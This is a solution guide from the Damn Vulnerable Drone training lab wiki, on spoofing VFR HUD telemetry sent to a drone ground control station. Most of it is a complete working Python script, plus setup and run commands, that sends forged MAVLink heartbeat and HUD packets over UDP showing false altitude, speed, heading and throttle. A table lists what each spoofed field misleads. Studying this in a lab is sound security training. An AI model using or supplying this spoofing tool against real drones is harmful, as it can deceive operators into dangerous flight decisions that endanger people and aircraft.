# VFR HUD Spoofing

**Category:** Protocol Tampering

**Tagline:** *Spoofing the VFR HUD (Visual Flight Reference Heads-Up Display) data to mislead the Ground Control Station (GCS) about the drone's flight status.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/VFR-HUD-Spoofing)

---

## Description

VFR HUD spoofing involves sending false VFR HUD data (airspeed, ground speed, altitude, climb rate, heading, and throttle) to the Ground Control Station (GCS) to mislead it about the drone's actual flight status. This can cause the operator to make incorrect decisions based on the spoofed data.

---

## Resources

- [MAVLink Protocol](https://mavlink.io/en/)
- [PyMAVLink Documentation](https://mavlink.io/en/mavgen_python/)

---

## Solution Guide

### Step 1. Setup

```bash
sudo apt-get update
sudo apt-get install python3 python3-pip
pip3 install pymavlink scapy
```

### Step 2. Create the Script

Save the following code as `vfr-hud-spoofing.py`:

```python
from pymavlink import mavutil
from scapy.all import *
import time
import sys
import random

def create_heartbeat(mav):
    return mav.heartbeat_encode(
        type=mavutil.mavlink.MAV_TYPE_QUADROTOR,
        autopilot=mavutil.mavlink.MAV_AUTOPILOT_ARDUPILOTMEGA,
        base_mode=mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
        custom_mode=3,
        system_status=mavutil.mavlink.MAV_STATE_ACTIVE,
        mavlink_version=3
    ).pack(mav)

def create_vfr_hud(mav, airspeed=0.0, groundspeed=0.0, heading=180, throttle=0, alt=0.0, climb=0.0):
    """Spoof VFR HUD telemetry data"""
    return mav.vfr_hud_encode(
        airspeed=airspeed,
        groundspeed=groundspeed,
        heading=heading,
        throttle=throttle,
        alt=alt,
        climb=climb
    ).pack(mav)

def spoof_vfr_hud(target_ip, target_port):
    mav = mavutil.mavlink.MAVLink(None)
    mav.srcSystem = 1
    mav.srcComponent = 1

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    print(f"Spoofing VFR HUD to {target_ip}:{target_port}")

    while True:
        hb = create_heartbeat(mav)
        sock.sendto(hb, (target_ip, target_port))

        # Spoof: show drone flying at 500m altitude and 100 m/s
        hud = create_vfr_hud(
            mav,
            airspeed=100.0,    # Fake 100 m/s airspeed
            groundspeed=100.0,
            heading=random.randint(0, 359),
            throttle=100,      # Full throttle shown
            alt=500.0,         # Fake 500m altitude
            climb=10.0         # Climbing at 10 m/s
        )
        sock.sendto(hud, (target_ip, target_port))
        print("Sent spoofed VFR HUD: alt=500m, spd=100m/s, throttle=100%")
        time.sleep(0.1)

if __name__ == '__main__':
    target_ip = sys.argv[1] if len(sys.argv) > 1 else '10.13.0.3'
    spoof_vfr_hud(target_ip, 14550)
```

### Step 3. Run the Script

```bash
python3 vfr-hud-spoofing.py 10.13.0.3
```

### HUD Fields That Can Be Spoofed

| Field | Description | Spoofing Impact |
|-------|-------------|-----------------|
| `airspeed` | Airspeed in m/s | Show overspeed warning |
| `groundspeed` | Ground speed in m/s | Hide actual movement |
| `heading` | Heading in degrees | Mislead navigation |
| `throttle` | Throttle percentage | Hide motor state |
| `alt` | Altitude in meters | Show wrong altitude |
| `climb` | Climb rate in m/s | Show false descent |
